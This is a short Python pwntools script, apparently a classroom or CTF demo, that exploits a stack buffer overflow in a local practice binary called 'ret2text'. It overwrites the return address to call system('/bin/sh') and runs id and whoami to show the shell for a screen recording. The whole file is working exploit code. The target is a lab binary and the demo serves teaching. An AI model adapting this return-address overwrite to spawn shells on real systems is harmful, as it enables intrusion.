#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2text 演示脚本：跑通后执行 id/whoami，输出干净，适合录屏/截图。"""
from pwn import *
import os

context(arch='i386', os='linux', log_level='error')

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'ret2text')
OFFSET = 0x6c + 4
TARGET = 0x0804863a          # mov [esp], "/bin/sh"; call system@plt


def main():
    sh = process(BIN)
    sh.sendline(b'A' * OFFSET + p32(TARGET))
    sh.sendline(b'echo; id | cut -d" " -f1; whoami; uname -m; echo __PWNED__')
    out = sh.recvuntil(b'__PWNED__', timeout=5)
    print(out.decode(errors='replace'))
    sh.close()


if __name__ == '__main__':
    main()
